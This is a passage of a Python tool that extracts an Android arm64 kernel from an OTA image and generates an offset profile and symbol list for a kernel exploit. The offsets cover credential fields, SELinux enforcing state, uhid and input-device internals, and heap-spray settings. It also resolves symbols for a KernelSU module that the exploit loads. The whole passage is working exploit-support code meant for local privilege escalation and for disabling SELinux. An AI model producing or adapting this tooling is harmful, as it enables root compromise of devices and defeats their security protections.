    profile["ts_off_real_cred"] = offs("task_struct", "real_cred")
    profile["ts_off_comm"] = offs("task_struct", "comm")
    for key, value in PROFILE_TAIL_INTS:
        profile[key] = value
    profile["input_dev_size"] = sizes["input_dev"]
    profile["input_handle_size"] = sizes["input_handle"]
    profile["cap_last_cap"] = cap_last_cap
    profile["cap_full_mask"] = cap_full_mask
    profile["uhid_input_buf_data_off"] = uhid_input_buf_data_off
    profile["uhid_waitq_head_off"] = offs("uhid_device", "head")
    profile["uhid_outq_off"] = offs("uhid_device", "outq")
    profile["uhid_worker_off"] = offs("uhid_device", "worker")
    profile["uhid_worker_func_off"] = uhid_worker_func_off
    profile["uhid_serial_read_base_off"] = uhid_serial_read_base_off
    profile["input_dev_evbit_off"] = offs("input_dev", "evbit")
    profile["input_dev_swbit_off"] = offs("input_dev", "swbit")
    profile["input_dev_grab_off"] = offs("input_dev", "grab")
    profile["input_dev_event_lock_off"] = offs("input_dev", "event_lock")
    profile["input_dev_num_vals_off"] = offs("input_dev", "num_vals")
    profile["input_dev_max_vals_off"] = offs("input_dev", "max_vals")
    profile["input_dev_vals_off"] = offs("input_dev", "vals")
    profile["input_dev_absbit_off"] = offs("input_dev", "absbit")
    profile["input_dev_absinfo_off"] = offs("input_dev", "absinfo")
    profile["input_dev_event_off"] = offs("input_dev", "event")
    profile["input_dev_hlist_off"] = offs("input_dev", "h_list")
    profile["input_dev_inhibited_off"] = offs("input_dev", "inhibited")
    profile["input_dev_id_off"] = offs("input_dev", "id")
    profile["input_dev_node_off"] = offs("input_dev", "node")
    profile["absinfo_size"] = sizes["input_absinfo"]
    profile["input_handle_dev_off"] = offs("input_handle", "dev")
    profile["input_handle_handler_off"] = offs("input_handle", "handler")
    profile["input_handle_events_off"] = offs("input_handle", "handle_events")
    profile["input_handler_event_off"] = offs("input_handler", "event")
    profile["cred_uid_off"] = offs("cred", "uid")
    profile["cred_euid_off"] = offs("cred", "euid")
    profile["cred_securebits_off"] = offs("cred", "securebits")
    profile["cred_cap_permitted_off"] = offs("cred", "cap_permitted")
    profile["cred_cap_effective_off"] = offs("cred", "cap_effective")
    profile["cred_cap_bset_off"] = offs("cred", "cap_bset")
    profile["cred_security_off"] = offs("cred", "security")
    profile["cred_user_off"] = offs("cred", "user")
    profile["cred_user_ns_off"] = offs("cred", "user_ns")
    profile["cred_rcu_off"] = cred_rcu_off
    profile["cred_rcu_size"] = cred_rcu_size
    profile["selinux_enforcing_off"] = offs("selinux_state", "enforcing")
    profile["selinux_initialized_off"] = offs("selinux_state", "initialized")
    for key, value in PROFILE_SPRAY_INTS:
        profile[key] = value
    for key, value in PROFILE_PM_STRINGS:
        profile[key] = value
    for key, value in PROFILE_PM_INTS:
        profile[key] = value
    for key, value in PROFILE_STRINGS:
        profile[key] = value

    if release == VERIFIED_RELEASE:
        profile["verified"] = 1
    return profile


def validate_profile(profile):
    bad = [k for k, v in profile.items() if v is None]
    if bad:
        raise GenError("profile has unresolved fields: " + ", ".join(bad))


# ---------------------------------------------------------------------------
# LKM ELF parsing
# ---------------------------------------------------------------------------

def lkm_undefined_symbols(path):
    data = Path(path).read_bytes()
    if len(data) < 64 or data[:4] != b"\x7fELF":
        raise GenError("%s is not an ELF file" % path)
    if data[4] != 2 or data[5] != 1:
        raise GenError("%s is not a 64-bit little-endian ELF" % path)
    e_shoff = struct.unpack_from("<Q", data, 40)[0]
    e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHH", data, 58)
    if e_shoff == 0 or e_shentsize < 64 or e_shnum == 0:
        raise GenError("%s has no section header table" % path)
    sections = []
    for i in range(e_shnum):
        off = e_shoff + i * e_shentsize
        if off + 64 > len(data):
            raise GenError("%s: truncated section header table" % path)
        (sh_name, sh_type, sh_flags, sh_addr, sh_offset, sh_size, sh_link,
         sh_info, sh_addralign, sh_entsize) = struct.unpack_from(
             "<IIQQQQIIQQ", data, off)
        sections.append({
            "type": sh_type, "offset": sh_offset, "size": sh_size,
            "link": sh_link, "entsize": sh_entsize,
        })
    symtab = next((s for s in sections if s["type"] == 2), None)  # SHT_SYMTAB
    if symtab is None:
        raise GenError("%s has no .symtab section" % path)
    strtab = sections[symtab["link"]]
    str_off, str_size = strtab["offset"], strtab["size"]
    ent = symtab["entsize"] or 24
    names = set()
    count = symtab["size"] // ent
    for i in range(count):
        off = symtab["offset"] + i * ent
        st_name, st_info, st_other, st_shndx = struct.unpack_from("<IBBH", data, off)
        if st_shndx != 0 or st_name == 0:
            continue
        end = data.find(b"\x00", str_off + st_name, str_off + str_size)
        if end < 0:
            continue
        name = data[str_off + st_name:end].decode("utf-8", "replace")
        if name:
            names.add(name)
    if not names:
        raise GenError("no undefined symbols found in %s" % path)
    names.add("init_cred")  # appended by the exploit's track_throne patch
    return sorted(names)


def format_ko_syms(names, symbols, release):
    missing = [n for n in names if n not in symbols]
    if missing:
        preview = ", ".join(missing[:10])
        more = "" if len(missing) <= 10 else " (+%d more)" % (len(missing) - 10)
        raise GenError("LKM symbols missing from kernel kallsyms: " + preview + more)
    lines = [
        "# format: 1",
        "# kernel_release: %s" % release,
        "# symbol_count: %d" % len(names),
    ]
    for name in names:
        lines.append("%s 0x%x" % (name, symbols[name]))
    return "\n".join(lines) + "\n"


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main(argv=None):
    ap = argparse.ArgumentParser(
        description="Regenerate profile.json and ko-syms.txt from a stock OTA "
                    "(no third-party dependencies)")
    ap.add_argument("--input", required=True,
                    help="OTA zip, payload.bin, boot.img, or raw arm64 Image")
    ap.add_argument("--lkm", required=True,
                    help="KernelSU LKM .ko matching the target KMI")
    ap.add_argument("--out-dir", default="payload",
                    help="directory for profile.json and ko-syms.txt "
                         "(default: payload)")
    ap.add_argument("--release", help="override kernel release string")
    ap.add_argument("--label", help="profile label (default: adapted from <release>)")
    ap.add_argument("--partition", default="boot",
                    help="partition to extract from payload (default: boot)")
    ap.add_argument("--image-out", help="optionally save the extracted raw Image")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args(argv)

    try:
        image, source = load_kernel(args.input, args.partition)
        _check_arm64_image(image)
        banner_release = find_release(image)
        release = args.release or banner_release
        if args.release and args.release != banner_release:
            print("[!] --release %s differs from kernel banner %s" %
                  (args.release, banner_release), file=sys.stderr)

        config_text = extract_config(image)
        btf, btf_off = extract_btf(image)
        symbols, sorted_addresses, kinfo = parse_kallsyms(image)

        warnings = []
        label = args.label or "adapted from %s" % release
        profile = build_profile(image, btf, config_text, symbols, sorted_addresses,
                                release, label, warnings)
        if warnings:
            profile["verified"] = 0
        validate_profile(profile)

        names = lkm_undefined_symbols(args.lkm)
        syms_text = format_ko_syms(names, symbols, release)

        out_dir = Path(args.out_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        profile_path = out_dir / "profile.json"
        syms_path = out_dir / "ko-syms.txt"
        profile_text = json.dumps(profile, indent=2) + "\n"
        with open(profile_path, "w", encoding="utf-8", newline="\n") as f:
            f.write(profile_text)
        with open(syms_path, "w", encoding="utf-8", newline="\n") as f:
            f.write(syms_text)
        if args.image_out:
            with open(args.image_out, "wb") as f:
                f.write(image)

        if not args.quiet:
            for w in warnings:
                print("[!] " + w, file=sys.stderr)
            print("[+] source      : %s (%s)" % (args.input, source))
            print("[+] Image       : %d bytes, sha256 %s" %
                  (len(image), hashlib.sha256(image).hexdigest()))
            print("[+] release     : %s" % release)
            print("[+] kallsyms    : %d symbols (count=%d, relative_base=0x%x)" %
                  (len(symbols), kinfo["num_syms"], kinfo["relative_base"]))
            print("[+] BTF         : offset 0x%x, %d types" % (btf_off, len(btf.types)))
            print("[+] config      : mem_alloc_profiling=%s" %
                  mem_alloc_mode(config_text))
            print("[+] profile     : %s (cred_site_low21=0x%x, %d fields)" %
                  (profile_path, profile["cred_site_low21"], len(profile)))
            print("[+] ko-syms     : %s (%d symbols)" % (syms_path, len(names)))
            print("[+] sha256 profile.json : %s" %
                  hashlib.sha256(profile_text.encode()).hexdigest())
            print("[+] sha256 ko-syms.txt  : %s" %
                  hashlib.sha256(syms_text.encode()).hexdigest())
        return 0
    except (GenError, OSError, zipfile.BadZipFile, struct.error) as exc:
        print("error: %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
